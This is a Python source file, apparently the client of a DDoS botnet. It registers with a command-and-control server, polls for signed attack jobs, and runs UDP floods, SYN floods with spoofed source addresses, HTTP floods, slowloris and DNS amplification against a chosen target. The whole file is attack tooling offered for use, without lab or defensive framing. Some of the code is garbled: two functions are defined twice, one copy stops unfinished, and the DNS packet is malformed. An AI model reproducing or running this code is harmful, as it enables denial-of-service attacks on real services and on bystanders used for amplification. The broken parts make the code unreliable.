# bot.py
import os, sys, time, json, hmac, hashlib, socket, threading, random, urllib.request

C2 = "http://127.0.0.1:8000"
SECRET = b"change-this-signing-key"
BOT_ID = hashlib.sha256(
    f"{socket.gethostname()}-{random.random()}".encode()).hexdigest()[:16]

def verify(body: str, sig: str) -> bool:
    return hmac.compare_digest(
        hmac.new(SECRET, body.encode(), hashlib.sha256).hexdigest(), sig)

def register():
    payload = json.dumps({"bot_id": BOT_ID, "os": sys.platform,
                          "arch": os.uname().machine}).encode()
    req = urllib.request.Request(f"{C2}/register", data=payload,
                                 headers={"Content-Type": "application/json"})
    urllib.request.urlopen(req, timeout=10)

def poll():
    raw = urllib.request.urlopen(f"{C2}/poll/{BOT_ID}", timeout=10).read()
    data = json.loads(raw)
    body = json.dumps(data["jobs"], sort_keys=True)
    if not verify(body, data["sig"]):
        return []
    return data["jobs"]

def run_job(job):
    mode = job["mode"]
    if mode == "udp":      udp_flood(job)
    elif mode == "syn":    syn_flood(job)
    elif mode == "http":   http_flood(job)
    elif mode == "slow":   slowloris(job)
    elif mode == "dns":    dns_amp(job)

def udp_flood(j):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    payload = os.urandom(1024)
    end = time.time() + j["duration"]
    while time.time() < end:
        try:
            s.sendto(payload, (j["target"], j["port"]))
        except OSError:
            pass
    s.close()

def syn_flood(j):
    """Raw-socket SYN flood — needs root."""
    import struct
    s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)
    s.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
    def checksum(data):
        if len(data) % 2: data += b"\x00"
        s_ = sum(struct.unpack("!%dH" % (len(data)//2), data))
        s_ = (s_ >> 16) + (s_ & 0xFFFF)
        s_ = ~s_ & 0xFFFF
        return s_
    end = time.time() + j["duration"]
    while time.time() < end:
        src_ip = socket.inet_ntoa(struct.pack("!I", random.randint(0, 0xFFFFFFFF)))
        ihl_ver = 0x45
        total_len = 40
        ip_hdr = struct.pack("!BBHHHBBH4s4s",
            ihl_ver, 0, total_len, random.randint(0, 65535),
            0, 64, socket.IPPROTO_TCP, 0,
            socket.inet_aton(src_ip), socket.inet_aton(j["target"]))
        tcp_hdr = struct.pack("!HHLLBBHHH",
            random.randint(1024, 65535), j["port"], 0, 0,
            0x02, 0x02, 64240, 0, 0)
        pseudo = struct.pack("!4s4sBBH",
            socket.inet_aton(src_ip), socket.inet_aton(j["target"]),
            0, socket.IPPROTO_TCP, len(tcp_hdr))
        tcp_csum = checksum(pseudo + tcp_hdr)
        tcp_hdr = struct.pack("!HHLLBBH",
            random.randint(1024, 65535), j["port"], 0, 0,
            0x02, 0x02, 64240) + struct.pack("!H", tcp_csum) + struct.pack("!H", 0)
        try:
            s.sendto(ip_hdr + tcp_hdr, (j["target"], 0))
        except OSError:
            pass

def http_flood(j):
    import ssl, http.client
    ua_pool = ["Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
               "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)",
               "Mozilla/5.0 (X11; Linux x86_64)"]
    end = time.time() + j["duration"]
    while time.time() < end:
        try:
            conn = http.client.HTTPConnection(j["target"], j["port"], timeout=5)
            path = "/?" + str(random.randint(0, 999999))
            conn.request("GET", path, headers={
                "User-Agent": random.choice(ua_pool),
                "Accept": "*/*",
                "Connection": "keep-alive"})
            conn.getresponse().read(256)
            conn.close()
        except Exception:
            pass

def slowloris(j):
    """Hold many half-open HTTP requests."""
    sockets = []
    end = time.time() + j["duration"]
    host, port = j["target"], j["port"]
    for _ in range(200):
        try:
            s = socket.socket()
            s.settimeout(5)
            s.connect((host, port))
            s.send(b"GET / HTTP/1.1\r\nHost: " + host.encode() + b"\r\n")
            s.send(b"X-a: " + str(random.randint(0, 10000)).encode() + b"\r\n")
            sockets.append(s)
        except Exception:
            pass
def slowloris(j):
    """Hold many half-open HTTP requests."""
    sockets = []
    host, port = j["target"], j["port"]
    end = time.time() + j["duration"]
    while time.time() < end:
        for s in list(sockets):
            try:
                s.send(b"X-a: " + str(random.randint(0, 10000)).encode() + b"\r\n")
            except Exception:
                sockets.remove(s)
        while len(sockets) < 200:
            try:
                s = socket.socket()
                s.settimeout(5)
                s.connect((host, port))
                s.send(b"GET / HTTP/1.1\r\nHost: " + host.encode() + b"\r\n")
                s.send(b"X-a: " + str(random.randint(0, 10000)).encode() + b"\r\n")
                sockets.append(s)
            except Exception:
                break
        time.sleep(10)
    for s in sockets:
        try: s.close()
        except Exception: pass

def dns_amp(j):
    """DNS ANY query flood (amplification when sent to open resolvers)."""
    import struct
    q = b"\xc0\x0c"                      # pointer to QNAME at offset 12
    query = struct.pack("!HHHHHH", random.randint(0, 65535), 0x0100, 1, 0, 0, 0)
    query += q + struct.pack("!HH", 255, 1)   # ANY class IN
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    end = time.time() + j["duration"]
    while time.time() < end:
        try:
            s.sendto(query, (j["target"], j["port"] or 53))
        except OSError:
            pass
    s.close()

ACTIVE_THREADS = []

def run_job(job):
    fn = {"udp": udp_flood, "syn": syn_flood, "http": http_flood,
          "slow": slowloris, "dns": dns_amp}.get(job["mode"])
    if not fn:
        return
    t = threading.Thread(target=fn, args=(job,), daemon=True)
    t.start()
    return t

def main():
    try:
        register()
    except Exception:
        pass
    seen = set()
    while True:
        try:
            jobs = poll()
            for job in jobs:
                if job["id"] not in seen:
                    seen.add(job["id"])
                    run_job(job)
        except Exception:
            pass
        time.sleep(15)

if __name__ == "__main__":
    main()
